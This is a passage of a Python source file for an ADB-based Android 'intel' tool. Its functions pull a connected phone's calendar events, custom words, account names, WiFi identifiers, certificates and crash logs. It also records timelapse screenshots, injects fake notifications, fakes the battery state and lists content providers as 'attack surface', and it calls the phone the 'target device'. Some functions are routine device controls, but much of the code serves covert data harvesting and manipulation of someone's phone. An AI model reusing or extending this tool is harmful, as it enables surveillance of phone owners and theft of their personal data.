        "shell", "content", "query",
        "--uri", "content://com.android.calendar/events",
        "--projection", "title:description:dtstart:dtend:eventLocation"]
    stdout_cal, _, code_cal = run_adb_command(args_cal)

    if code_cal == 0 and stdout_cal.strip() and "Permission Denial" not in stdout_cal:
        import re as _re
        results.append("--- CALENDAR EVENTS ---")
        for line in stdout_cal.splitlines():
            if "Row:" in line:
                title = _re.search(r'title=([^,]+)', line)
                desc = _re.search(r'description=([^,]+)', line)
                dtstart = _re.search(r'dtstart=(\d+)', line)
                loc = _re.search(r'eventLocation=([^,\)]+)', line)

                if title:
                    entry = f"  EVENT: {title.group(1).strip()}"
                    if dtstart:
                        from datetime import datetime as _dt
                        try:
                            ts = _dt.fromtimestamp(int(dtstart.group(1)) / 1000).strftime("%Y-%m-%d %H:%M")
                            entry += f" | {ts}"
                        except:
                            pass
                    if loc and loc.group(1).strip() not in ("NULL", ""):
                        entry += f" | Location: {loc.group(1).strip()}"
                    if desc and desc.group(1).strip() not in ("NULL", ""):
                        entry += f"\n    Desc: {desc.group(1).strip()[:80]}"
                    results.append(entry)
        results.append("")
    else:
        results.append("  Calendar events: Permission denied or no calendar app found.\n")

    # User dictionary / notes (Memo/Keep-like data via user_dictionary)
    args_dict = ["-s", device_id, "shell", "content", "query",
                 "--uri", "content://user_dictionary/words"] if device_id else [
        "shell", "content", "query", "--uri", "content://user_dictionary/words"]
    stdout_dict, _, code_dict = run_adb_command(args_dict)

    if code_dict == 0 and stdout_dict.strip():
        results.append("--- USER DICTIONARY / CUSTOM WORDS ---")
        import re as _re
        words = _re.findall(r'word=([^,\)]+)', stdout_dict)
        if words:
            results.extend(f"  {w.strip()}" for w in words[:50])
        results.append("")

    try:
        with open(local_path, 'w', encoding='utf-8') as f:
            f.write("\n".join(results))
        return True, f"Calendar & Notes data saved to {local_path}"
    except Exception as e:
        return False, f"Failed to save: {str(e)}"


# ============================================================
# PHASE 15: DEVICE MANIPULATION — ALARM & NOTIFICATION
# ============================================================

def set_alarm(hour, minute, label="CECANG ALARM", device_id=None):
    """Sets an alarm on the device using Android's AlarmClock intent."""
    # Use am start with ACTION_SET_ALARM intent
    am_cmd = (
        f"am start -a android.intent.action.SET_ALARM "
        f"--ei android.intent.extra.alarm.HOUR {hour} "
        f"--ei android.intent.extra.alarm.MINUTES {minute} "
        f"--es android.intent.extra.alarm.MESSAGE '{label}' "
        f"--ez android.intent.extra.alarm.SKIP_UI true"
    )
    args = ["-s", device_id, "shell", am_cmd] if device_id else ["shell", am_cmd]
    stdout, stderr, code = run_adb_command(args)

    if code == 0:
        return True, f"Alarm SET for {hour:02d}:{minute:02d} — Label: '{label}'\n[Note] If 'SKIP_UI true' is not supported, the Clock app will open instead."
    return False, f"Failed to set alarm: {stderr or stdout}"


def send_notification(title, text, device_id=None):
    """Sends a fake notification to the device via ADB shell service call."""
    # Use am broadcast to send a test notification via shell
    # We use a media notification trick since it doesn't need a helper app
    notif_cmd = (
        f"service call notification 1 i32 1 s16 'android' s16 'android' "
        f"i32 0 s16 '{title}' s16 '{text}'"
    )
    args = ["-s", device_id, "shell", notif_cmd] if device_id else ["shell", notif_cmd]
    stdout, stderr, code = run_adb_command(args)

    # Alternative: trigger via am startservice on some Android builds
    if code != 0 or not stdout.strip():
        # Fallback: Use am broadcast with BOOT_COMPLETED to trigger system-level notifications
        alt_cmd = (
            f"am broadcast -a android.intent.action.SEND "
            f"--es android.intent.extra.TEXT '{title}: {text}' "
            f"-t text/plain"
        )
        args2 = ["-s", device_id, "shell", alt_cmd] if device_id else ["shell", alt_cmd]
        stdout2, stderr2, code2 = run_adb_command(args2)
        if code2 == 0:
            return True, f"Broadcast sent: '{title}' — '{text}'\n[Note] Notification may appear depending on Android version."

    if code == 0:
        return True, f"Notification injected: '{title}' — '{text}'"
    return False, f"Notification injection limited on modern Android (security restriction): {stderr or stdout}\n[TIP] Use Option [22] to launch an app that can send notifications instead."


# ============================================================
# PHASE 16: SYSTEM INTELLIGENCE — VERSIONS & CERTIFICATES
# ============================================================

def app_version_list(device_id=None):
    """Lists all installed apps with their version names and codes."""
    # Get all packages
    args_pkgs = ["-s", device_id, "shell", "pm", "list", "packages", "-f"] if device_id else [
        "shell", "pm", "list", "packages", "-f"]
    stdout_pkgs, _, code_pkgs = run_adb_command(args_pkgs)
    if code_pkgs != 0:
        return False, "Failed to list packages."

    import re as _re
    packages = _re.findall(r'package:.*?=([^\n]+)', stdout_pkgs)
    if not packages:
        packages = [l.replace("package:", "").strip() for l in stdout_pkgs.splitlines() if l.startswith("package:")]

    results = [
        f"=== APP VERSION CHECKER === ({len(packages)} total apps)\n",
        f"{'PACKAGE':<45} {'VERSION NAME':<20} {'CODE':>8}",
        "-" * 78,
    ]

    for pkg in sorted(packages):
        # Get version info
        args_ver = ["-s", device_id, "shell", "dumpsys", "package", pkg] if device_id else [
            "shell", "dumpsys", "package", pkg]
        out, _, c = run_adb_command(args_ver)
        if c == 0:
            ver_name = _re.search(r'versionName=([\S]+)', out)
            ver_code = _re.search(r'versionCode=(\d+)', out)
            vn = ver_name.group(1) if ver_name else "N/A"
            vc = ver_code.group(1) if ver_code else "N/A"
        else:
            vn, vc = "N/A", "N/A"

        results.append(f"  {pkg:<43} {vn:<20} {vc:>8}")

    results.append(f"\n  Total: {len(packages)} applications found")
    return True, "\n".join(results)


def dump_certificates(local_path, device_id=None):
    """Dumps trusted CA certificates installed on the device."""
    results = ["=== TRUSTED CA CERTIFICATES DUMP ===\n"]

    # System certs
    args_sys = ["-s", device_id, "shell", "ls", "/system/etc/security/cacerts/"] if device_id else [
        "shell", "ls", "/system/etc/security/cacerts/"]
    stdout_sys, _, code_sys = run_adb_command(args_sys)

    if code_sys == 0 and stdout_sys.strip():
        cert_files = stdout_sys.splitlines()
        results.append(f"--- SYSTEM TRUSTED CAs ({len(cert_files)} found) ---")
        for cf in cert_files[:30]:
            cf = cf.strip()
            if cf:
                # Try to read subject from cert
                args_read = ["-s", device_id, "shell", f"openssl x509 -in /system/etc/security/cacerts/{cf} -noout -subject 2>/dev/null"] if device_id else [
                    "shell", f"openssl x509 -in /system/etc/security/cacerts/{cf} -noout -subject 2>/dev/null"]
                out_cert, _, _ = run_adb_command(args_read)
                if out_cert.strip():
                    results.append(f"  [{cf}] {out_cert.strip()}")
                else:
                    results.append(f"  [{cf}]")
        if len(cert_files) > 30:
            results.append(f"  ... and {len(cert_files)-30} more")
        results.append("")
    else:
        results.append("  System certs: Could not access /system/etc/security/cacerts/\n")

    # User-installed certs (Android 7+)
    args_usr = ["-s", device_id, "shell", "ls", "/data/misc/user/0/cacerts-added/"] if device_id else [
        "shell", "ls", "/data/misc/user/0/cacerts-added/"]
    stdout_usr, _, code_usr = run_adb_command(args_usr)

    if code_usr == 0 and stdout_usr.strip() and "No such file" not in stdout_usr:
        usr_certs = [c.strip() for c in stdout_usr.splitlines() if c.strip()]
        results.append(f"--- USER-INSTALLED CAs ({len(usr_certs)} found) ---")
        if usr_certs:
            for uc in usr_certs:
                results.append(f"  [USER-CA] {uc}")
            results.append("\n  [!] User-installed certificates may indicate MITM proxy setup!")
        else:
            results.append("  No user-installed certificates found (normal).")
    else:
        results.append("--- USER-INSTALLED CAs ---")
        results.append("  None found or access denied (Root required for full access).")

    try:
        with open(local_path, 'w', encoding='utf-8') as f:
            f.write("\n".join(results))
        return True, f"Certificate dump saved to {local_path}"
    except Exception as e:
        return False, f"Failed to save: {str(e)}"


# ============================================================
# PHASE 17: ADVANCED OPS — EXTENDED ARSENAL (82-90)
# ============================================================

def screenshot_timelapse(count, interval, output_dir, device_id=None):
    """Spawns a timelapse screenshot recorder — captures N frames every X seconds."""
    script_name = "timelapse_capture.py"
    device_arg = f'"{device_id}"' if device_id else 'None'
    script_content = f"""
import subprocess, time, os, sys
from datetime import datetime

device_id = {device_arg}
count = {count}
interval = {interval}
output_dir = r"{output_dir}"

if not os.path.exists(output_dir):
    os.makedirs(output_dir)

def run_adb(args):
    cmd = ["adb"]
    if device_id: cmd += ["-s", device_id]
    cmd += args
    subprocess.run(cmd, capture_output=True)

print("=" * 56)
print("     [ SCREENSHOT TIMELAPSE RECORDER ACTIVE ]       ")
print("=" * 56)
print(f"Frames   : {{count}}")
print(f"Interval : {{interval}}s")
print(f"Output   : {{output_dir}}")
print("=" * 56 + "\\n")

for i in range(1, count + 1):
    now = datetime.now().strftime("%Y%m%d_%H%M%S")
    remote = f"/sdcard/tl_{{now}}.png"
    local  = os.path.join(output_dir, f"frame_{{i:04d}}_{{now}}.png")
    run_adb(["shell", "screencap", "-p", remote])
    run_adb(["pull", remote, local])
    run_adb(["shell", "rm", remote])
    pct = int(i / count * 100)
    bar = "█" * (pct // 5) + "░" * (20 - pct // 5)
    print(f"  [{{bar}}] {{pct:3d}}%  Frame {{i}}/{{count}} → {{os.path.basename(local)}}", flush=True)
    if i < count:
        time.sleep(interval)

print(f"\\n[+] TIMELAPSE COMPLETE — {{count}} frames saved to '{{output_dir}}'")
input("Press Enter to exit...")
"""
    try:
        with open(script_name, 'w', encoding='utf-8') as f:
            f.write(script_content)
        if os.name == 'nt':
            subprocess.Popen(["start", "cmd", "/c",
                f"title INTEL OPS: Timelapse Capture && python {script_name}"], shell=True)
        else:
            subprocess.Popen(["xterm", "-T", "Timelapse Capture", "-e", f"python3 {script_name}"])
        return True, f"Timelapse Recorder spawned! Capturing {count} frames every {interval}s → '{output_dir}'"
    except Exception as e:
        return False, str(e)


def full_device_report(local_path, device_id=None):
    """Generates a comprehensive device intel report covering hardware, software, network & security."""
    sections = []

    def adb_get(args):
        a = (["-s", device_id] if device_id else []) + args
        out, _, c = run_adb_command(a)
        return out.strip() if c == 0 else ""

    sections.append("=" * 65)
    sections.append("  VICTORY TERMINAL — FULL DEVICE INTEL REPORT")
    sections.append(f"  Generated: {__import__('datetime').datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    sections.append("=" * 65 + "\n")

    # Hardware
    sections.append("--- HARDWARE IDENTITY ---")
    for label, prop in [
        ("Brand",           "ro.product.brand"),
        ("Model",           "ro.product.model"),
        ("Device",          "ro.product.device"),
        ("Codename",        "ro.product.name"),
        ("SOC",             "ro.hardware"),
        ("CPU ABI",         "ro.product.cpu.abi"),
        ("Board",           "ro.product.board"),
    ]:
        val = adb_get(["shell", "getprop", prop])
        sections.append(f"  {label:<20}: {val or 'N/A'}")

    # Software
    sections.append("\n--- SOFTWARE & BUILD ---")
    for label, prop in [
        ("Android Version",  "ro.build.version.release"),
        ("SDK Level",        "ro.build.version.sdk"),
        ("Security Patch",   "ro.build.version.security_patch"),
        ("Build ID",         "ro.build.id"),
        ("Build Fingerprint","ro.build.fingerprint"),
        ("Build Type",       "ro.build.type"),
        ("Build Tags",       "ro.build.tags"),
    ]:
        val = adb_get(["shell", "getprop", prop])
        sections.append(f"  {label:<22}: {(val or 'N/A')[:60]}")

    # Memory
    sections.append("\n--- MEMORY & STORAGE ---")
    meminfo = adb_get(["shell", "cat", "/proc/meminfo"])
    for line in meminfo.splitlines()[:6]:
        sections.append(f"  {line.strip()}")

    df_out = adb_get(["shell", "df", "/sdcard"])
    sections.append(f"  SDCard: {df_out.splitlines()[-1].strip() if df_out else 'N/A'}")

    # Battery
    sections.append("\n--- BATTERY STATUS ---")
    bat = adb_get(["shell", "dumpsys", "battery"])
    for line in bat.splitlines():
        if any(k in line.lower() for k in ["level", "status", "health", "temperature", "voltage"]):
            sections.append(f"  {line.strip()}")

    # Network
    sections.append("\n--- NETWORK INTERFACES ---")
    ip_out = adb_get(["shell", "ip", "addr"])
    for line in ip_out.splitlines():
        if "inet " in line or (line.strip() and line[0].isdigit()):
            sections.append(f"  {line.strip()[:80]}")

    wifi_out = adb_get(["shell", "dumpsys", "wifi"])
    import re as _re
    ssid = _re.search(r'SSID: ([^\n]+)', wifi_out)
    bssid = _re.search(r'BSSID: ([^\n]+)', wifi_out)
    if ssid:  sections.append(f"  WiFi SSID: {ssid.group(1).strip()}")
    if bssid: sections.append(f"  WiFi BSSID: {bssid.group(1).strip()}")

    # Security
    sections.append("\n--- SECURITY POSTURE ---")
    selinux  = adb_get(["shell", "getenforce"])
    adb_enab = adb_get(["shell", "settings", "get", "global", "adb_enabled"])
    dev_mode = adb_get(["shell", "settings", "get", "global", "development_settings_enabled"])
    usb_dbg  = adb_get(["shell", "settings", "get", "global", "adb_wifi_enabled"])
    sections.append(f"  SELinux            : {selinux or 'N/A'}")
    sections.append(f"  ADB Debug Enabled  : {adb_enab or 'N/A'}")
    sections.append(f"  Developer Mode     : {dev_mode or 'N/A'}")
    sections.append(f"  ADB-over-WiFi      : {usb_dbg or 'N/A'}")

    # Accounts
    sections.append("\n--- ACCOUNTS (PARTIAL) ---")
    acc_out = adb_get(["shell", "dumpsys", "account"])
    accounts = [l.strip() for l in acc_out.splitlines() if "@" in l or "google" in l.lower()][:10]
    for a in accounts:
        sections.append(f"  {a[:80]}")
    if not accounts:
        sections.append("  No accounts detected (may need ADB auth level)")

    sections.append("\n" + "=" * 65)
    sections.append("  END OF REPORT")
    sections.append("=" * 65)

    output = "\n".join(sections)
    try:
        with open(local_path, 'w', encoding='utf-8') as f:
            f.write(output)
        return True, f"Full Device Report saved to {local_path}\n\n{output[:600]}..."
    except Exception as e:
        return False, f"Failed to save report: {str(e)}"


def volume_brightness_control(action, value, device_id=None):
    """Controls device volume (ringtone/media/alarm) or screen brightness via ADB."""
    if action == "volume_up":
        args = ["-s", device_id, "shell", "input", "keyevent", "24"] if device_id else ["shell", "input", "keyevent", "24"]
        for _ in range(int(value)):
            run_adb_command(args)
        return True, f"Volume raised {value} step(s)."

    elif action == "volume_down":
        args = ["-s", device_id, "shell", "input", "keyevent", "25"] if device_id else ["shell", "input", "keyevent", "25"]
        for _ in range(int(value)):
            run_adb_command(args)
        return True, f"Volume lowered {value} step(s)."

    elif action == "volume_mute":
        args = ["-s", device_id, "shell", "input", "keyevent", "164"] if device_id else ["shell", "input", "keyevent", "164"]
        run_adb_command(args)
        return True, "Device MUTED."

    elif action == "brightness":
        val = max(0, min(255, int(value)))
        # Disable auto-brightness first
        args1 = ["-s", device_id, "shell", "settings", "put", "system", "screen_brightness_mode", "0"] if device_id else ["shell", "settings", "put", "system", "screen_brightness_mode", "0"]
        args2 = ["-s", device_id, "shell", "settings", "put", "system", "screen_brightness", str(val)] if device_id else ["shell", "settings", "put", "system", "screen_brightness", str(val)]
        run_adb_command(args1)
        stdout, stderr, code = run_adb_command(args2)
        if code == 0:
            pct = int(val / 255 * 100)
            return True, f"Screen brightness set to {val}/255 ({pct}%)."
        return False, f"Failed to set brightness: {stderr}"

    elif action == "brightness_auto":
        args = ["-s", device_id, "shell", "settings", "put", "system", "screen_brightness_mode", "1"] if device_id else ["shell", "settings", "put", "system", "screen_brightness_mode", "1"]
        stdout, stderr, code = run_adb_command(args)
        return (True, "Auto-brightness RE-ENABLED.") if code == 0 else (False, stderr)

    return False, "Unknown volume/brightness action."


def device_locator_ping(mode, device_id=None):
    """Makes the target device ring, vibrate, or flash screen — useful for locating it."""
    if mode == "vibrate":
        # Vibrate using input keyevent or service call
        cmd = "cmd vibrator vibrate 3000"
        args = ["-s", device_id, "shell", cmd] if device_id else ["shell", cmd]
        stdout, stderr, code = run_adb_command(args)
        if code != 0:
            # Fallback: trigger via ringtone
            args2 = ["-s", device_id, "shell", "input", "keyevent", "79"] if device_id else ["shell", "input", "keyevent", "79"]
            run_adb_command(args2)
        return True, "VIBRATION pulse sent! Target device should vibrate for 3 seconds."

    elif mode == "ring":
        # Max volume + play ringtone via intent
        args_vol = ["-s", device_id, "shell", "input", "keyevent", "24"] if device_id else ["shell", "input", "keyevent", "24"]
        for _ in range(10):
            run_adb_command(args_vol)
        ring_cmd = "am start -a android.intent.action.CALL_BUTTON"
        args_ring = ["-s", device_id, "shell", ring_cmd] if device_id else ["shell", ring_cmd]
        run_adb_command(args_ring)
        # Also trigger notification sound
        notif_cmd = "cmd media_session volume --stream 2 --set 15"
        args_notif = ["-s", device_id, "shell", notif_cmd] if device_id else ["shell", notif_cmd]
        run_adb_command(args_notif)
        return True, "RING signal sent! Volume maxed and ringtone triggered. Check if device rings."

    elif mode == "flash":
        # Flash screen by rapidly toggling brightness
        script_name = "flash_locator.py"
        device_arg = f'"{device_id}"' if device_id else 'None'
        script_content = f"""
import subprocess, time

device_id = {device_arg}

def adb(cmd):
    c = ["adb"]
    if device_id: c += ["-s", device_id]
    c += cmd
    subprocess.run(c, capture_output=True)

print("[DEVICE LOCATOR] Flashing screen 10x to locate device...")
for i in range(10):
    adb(["shell", "settings", "put", "system", "screen_brightness", "255"])
    time.sleep(0.4)
    adb(["shell", "settings", "put", "system", "screen_brightness", "0"])
    time.sleep(0.4)
    print(f"  Flash {{i+1}}/10", end="\\r")

adb(["shell", "settings", "put", "system", "screen_brightness_mode", "1"])
print("\\n[+] Flash sequence done. Auto-brightness restored.")
input("Press Enter to exit...")
"""
        try:
            with open(script_name, 'w', encoding='utf-8') as f:
                f.write(script_content)
            if os.name == 'nt':
                subprocess.Popen(["start", "cmd", "/c",
                    f"title DEVICE LOCATOR: Screen Flash && python {script_name}"], shell=True)
            else:
                subprocess.Popen(["xterm", "-T", "Device Locator", "-e", f"python3 {script_name}"])
            return True, "SCREEN FLASH sequence launched! Target screen will flash 10x."
        except Exception as e:
            return False, str(e)

    return False, "Unknown locator mode."


def app_permissions_audit(local_path, device_id=None):
    """Audits all installed apps and their granted dangerous permissions."""
    import re as _re

    # Get all 3rd-party + system packages
    args_pkgs = ["-s", device_id, "shell", "pm", "list", "packages"] if device_id else ["shell", "pm", "list", "packages"]
    stdout_pkgs, _, code = run_adb_command(args_pkgs)
    if code != 0:
        return False, "Failed to list packages."

    packages = [l.replace("package:", "").strip() for l in stdout_pkgs.splitlines() if l.startswith("package:")]

    DANGEROUS_PERMS = [
        "READ_CONTACTS", "WRITE_CONTACTS", "READ_CALL_LOG", "WRITE_CALL_LOG",
        "READ_SMS", "RECEIVE_SMS", "SEND_SMS", "READ_PHONE_STATE",
        "ACCESS_FINE_LOCATION", "ACCESS_COARSE_LOCATION", "ACCESS_BACKGROUND_LOCATION",
        "RECORD_AUDIO", "CAMERA", "READ_EXTERNAL_STORAGE", "WRITE_EXTERNAL_STORAGE",
        "READ_MEDIA_IMAGES", "READ_MEDIA_VIDEO", "READ_MEDIA_AUDIO",
        "BODY_SENSORS", "ACTIVITY_RECOGNITION", "USE_BIOMETRIC",
        "PROCESS_OUTGOING_CALLS", "GET_ACCOUNTS",
    ]

    results = ["=" * 70, "  APP PERMISSIONS AUDIT — DANGEROUS PERMISSIONS", "=" * 70, ""]
    flagged = []

    for pkg in sorted(packages)[:80]:  # Limit for speed
        args_dump = ["-s", device_id, "shell", "dumpsys", "package", pkg] if device_id else ["shell", "dumpsys", "package", pkg]
        out, _, c = run_adb_command(args_dump)
        if c != 0:
            continue

        granted = []
        for line in out.splitlines():
            for perm in DANGEROUS_PERMS:
                if perm in line and "granted=true" in line:
                    granted.append(perm)

        if granted:
            flagged.append((pkg, granted))

    if flagged:
        for pkg, perms in flagged:
            results.append(f"  ▶ {pkg}")
            for p in perms:
                results.append(f"      [GRANTED] android.permission.{p}")
            results.append("")
    else:
        results.append("  No dangerous permissions found (or ADB cannot read them without root).")

    results.append(f"\n  Audited: {len(packages)} packages | Flagged: {len(flagged)} apps")

    output = "\n".join(results)
    try:
        with open(local_path, 'w', encoding='utf-8') as f:
            f.write(output)
        return True, f"Permissions Audit saved to {local_path}\n  Flagged {len(flagged)} apps with dangerous permissions."
    except Exception as e:
        return False, str(e)


def battery_charge_control(action, device_id=None):
    """Controls charging behavior: pause charging, enable fast-charge, or reset."""
    if action == "pause":
        # Simulate battery by setting to plugged=none
        args = ["-s", device_id, "shell", "dumpsys", "battery", "set", "ac", "0"] if device_id else ["shell", "dumpsys", "battery", "set", "ac", "0"]
        run_adb_command(args)
        args2 = ["-s", device_id, "shell", "dumpsys", "battery", "set", "usb", "0"] if device_id else ["shell", "dumpsys", "battery", "set", "usb", "0"]
        _, _, code = run_adb_command(args2)
        return (True, "Charging PAUSED (simulated). Device reports as unplugged.") if code == 0 else (False, "Failed — may need root.")

    elif action == "resume":
        args = ["-s", device_id, "shell", "dumpsys", "battery", "reset"] if device_id else ["shell", "dumpsys", "battery", "reset"]
        _, _, code = run_adb_command(args)
        return (True, "Charging RESUMED. Battery sensor reset to real values.") if code == 0 else (False, "Reset failed.")

    elif action == "thermal":
        # Read thermal zones
        args = ["-s", device_id, "shell", "for f in /sys/class/thermal/thermal_zone*/temp; do echo \"$f: $(cat $f)\"; done"] if device_id else ["shell", "for f in /sys/class/thermal/thermal_zone*/temp; do echo \"$f: $(cat $f)\"; done"]
        stdout, _, code = run_adb_command(args)
        if not stdout.strip():
            # Fallback
            args2 = ["-s", device_id, "shell", "dumpsys", "battery"] if device_id else ["shell", "dumpsys", "battery"]
            stdout, _, _ = run_adb_command(args2)
        return True, f"Thermal Readings:\n{stdout[:800]}"

    return False, "Unknown battery action."


def screen_resolution_changer(action, width=None, height=None, dpi=None, device_id=None):
    """Changes screen resolution and DPI, or resets to default."""
    if action == "set":
        if not width or not height:
            return False, "Width and height required."
        args_size = ["-s", device_id, "shell", "wm", "size", f"{width}x{height}"] if device_id else ["shell", "wm", "size", f"{width}x{height}"]
        _, stderr, code = run_adb_command(args_size)
        if code != 0:
            return False, f"Failed to set size: {stderr}"
        if dpi:
            args_dpi = ["-s", device_id, "shell", "wm", "density", str(dpi)] if device_id else ["shell", "wm", "density", str(dpi)]
            run_adb_command(args_dpi)
        return True, f"Resolution set to {width}x{height}" + (f" @ {dpi} DPI" if dpi else "") + "\n[!] Some apps may need restart to adapt."

    elif action == "reset":
        args_size = ["-s", device_id, "shell", "wm", "size", "reset"] if device_id else ["shell", "wm", "size", "reset"]
        args_dpi  = ["-s", device_id, "shell", "wm", "density", "reset"] if device_id else ["shell", "wm", "density", "reset"]
        run_adb_command(args_size)
        _, _, code = run_adb_command(args_dpi)
        return True, "Screen resolution & DPI RESET to device defaults."

    elif action == "get":
        args = ["-s", device_id, "shell", "wm", "size"] if device_id else ["shell", "wm", "size"]
        args_d = ["-s", device_id, "shell", "wm", "density"] if device_id else ["shell", "wm", "density"]
        size_out, _, _ = run_adb_command(args)
        dpi_out,  _, _ = run_adb_command(args_d)
        return True, f"Current Screen:\n  {size_out.strip()}\n  {dpi_out.strip()}"

    return False, "Unknown action."


def installed_providers_list(device_id=None):
    """Lists all registered ContentProviders — reveals hidden data sources and attack surfaces."""
    import re as _re

    args = ["-s", device_id, "shell", "dumpsys", "package", "providers"] if device_id else ["shell", "dumpsys", "package", "providers"]
    stdout, stderr, code = run_adb_command(args)

    if code != 0 or not stdout.strip():
        # Fallback: query from all packages
        return False, f"Failed to list providers: {stderr or 'no output'}"

    results = ["=" * 60, "  INSTALLED CONTENT PROVIDERS", "=" * 60, ""]

    provider_blocks = _re.findall(r'Provider\{[^}]+\}[^\n]*', stdout)
    if not provider_blocks:
        # Parse line-by-line
        lines = [l.strip() for l in stdout.splitlines() if "provider" in l.lower() or "authority" in l.lower()]
        for l in lines[:50]:
            results.append(f"  {l[:80]}")
    else:
        for pb in provider_blocks[:60]:
            results.append(f"  ► {pb[:80]}")
            results.append("")

    # Highlight sensitive providers
    SENSITIVE = ["sms", "contacts", "call_log", "calendar", "media", "settings", "account", "clipboard"]
    results.append("\n--- SENSITIVE PROVIDERS (attack surface) ---")
    for line in stdout.splitlines():
        ll = line.lower()
        if any(s in ll for s in SENSITIVE):
            results.append(f"  [!] {line.strip()[:80]}")

    results.append(f"\n  Total blocks found: {len(provider_blocks)}")
    return True, "\n".join(results)


def crash_log_extractor(local_path, device_id=None):
    """Extracts ANR traces, crash tombstones and kernel panics from the device."""
    results = ["=" * 65, "  CRASH LOG & TOMBSTONE EXTRACTOR", "=" * 65, ""]
    found_any = False

    # 1. Recent crash logs from logcat
    args_log = ["-s", device_id, "shell", "logcat", "-d", "-b", "crash", "-t", "50"] if device_id else ["shell", "logcat", "-d", "-b", "crash", "-t", "50"]
    stdout_log, _, code_log = run_adb_command(args_log)
    if code_log == 0 and stdout_log.strip():
        results.append("--- CRASH LOGCAT (last 50 lines) ---")
        results.append(stdout_log.strip())
        results.append("")
        found_any = True

    # 2. ANR traces
    args_anr = ["-s", device_id, "shell", "ls", "/data/anr/"] if device_id else ["shell", "ls", "/data/anr/"]
    stdout_anr, _, code_anr = run_adb_command(args_anr)
    if code_anr == 0 and stdout_anr.strip():
        results.append("--- ANR TRACES (found in /data/anr/) ---")
        anr_files = [f.strip() for f in stdout_anr.splitlines() if f.strip()]
        for af in anr_files[:3]:
            results.append(f"  [ANR] /data/anr/{af}")
            # Pull first ANR file
            pull_args = ["-s", device_id, "pull", f"/data/anr/{af}", "."] if device_id else ["pull", f"/data/anr/{af}", "."]
            run_adb_command(pull_args)
        found_any = True

    # 3. Tombstones (requires root or debuggable build)
    args_tomb = ["-s", device_id, "shell", "ls", "/data/tombstones/"] if device_id else ["shell", "ls", "/data/tombstones/"]
    stdout_tomb, _, code_tomb = run_adb_command(args_tomb)
    if code_tomb == 0 and stdout_tomb.strip() and "Permission denied" not in stdout_tomb:
        results.append("--- TOMBSTONES (crash dumps) ---")
        tb_files = [f.strip() for f in stdout_tomb.splitlines() if f.strip()]
        for tf in tb_files[:5]:
            results.append(f"  [TOMBSTONE] /data/tombstones/{tf}")
        results.append(f"  Total: {len(tb_files)} tombstone(s)")
        found_any = True
    elif "Permission denied" in (stdout_tomb or ""):
        results.append("--- TOMBSTONES --- (Root required to access /data/tombstones/)")

    # 4. Last kernel panic (dmesg)
    args_dmesg = ["-s", device_id, "shell", "dmesg", "|", "tail", "-n", "30"] if device_id else ["shell", "dmesg"]
    stdout_dmesg, _, code_dmesg = run_adb_command(args_dmesg)
    if code_dmesg == 0 and stdout_dmesg.strip():
        panic_lines = [l for l in stdout_dmesg.splitlines() if "panic" in l.lower() or "oops" in l.lower() or "fatal" in l.lower()]
        if panic_lines:
            results.append("\n--- KERNEL PANICS / OOPS (dmesg) ---")
            results.extend(f"  {l.strip()[:80]}" for l in panic_lines[:10])
            found_any = True

    if not found_any:
        results.append("  No crash logs found. Device appears stable.")
        results.append("  (Some logs require root or a debug build to access.)")

    output = "\n".join(results)
    try:
        with open(local_path, 'w', encoding='utf-8') as f:
            f.write(output)
        return True, f"Crash logs extracted to {local_path}\n\n{output[:600]}"
    except Exception as e:
        return False, f"Failed to save: {str(e)}"
